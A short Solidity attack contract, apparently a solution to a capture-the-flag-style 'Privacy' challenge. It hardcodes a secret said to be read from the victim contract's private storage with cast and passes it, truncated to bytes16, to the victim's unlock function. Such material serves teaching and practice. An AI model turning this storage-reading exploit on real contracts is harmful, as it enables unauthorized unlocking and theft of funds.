// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;

interface IPrivacy {
    function unlock(bytes16 _key) external;
}

contract LockAttack {
    address victim;
    bytes32 secret = 0x1cf6e28a807fb8946e55739afa4b8811a570e3d00d36cb0b41f82f227232b746; //using cast-cli

    constructor(address _victim) {
        victim = _victim;
    }

    function crackUnlock() public {
        IPrivacy(victim).unlock(bytes16(secret));
    }
}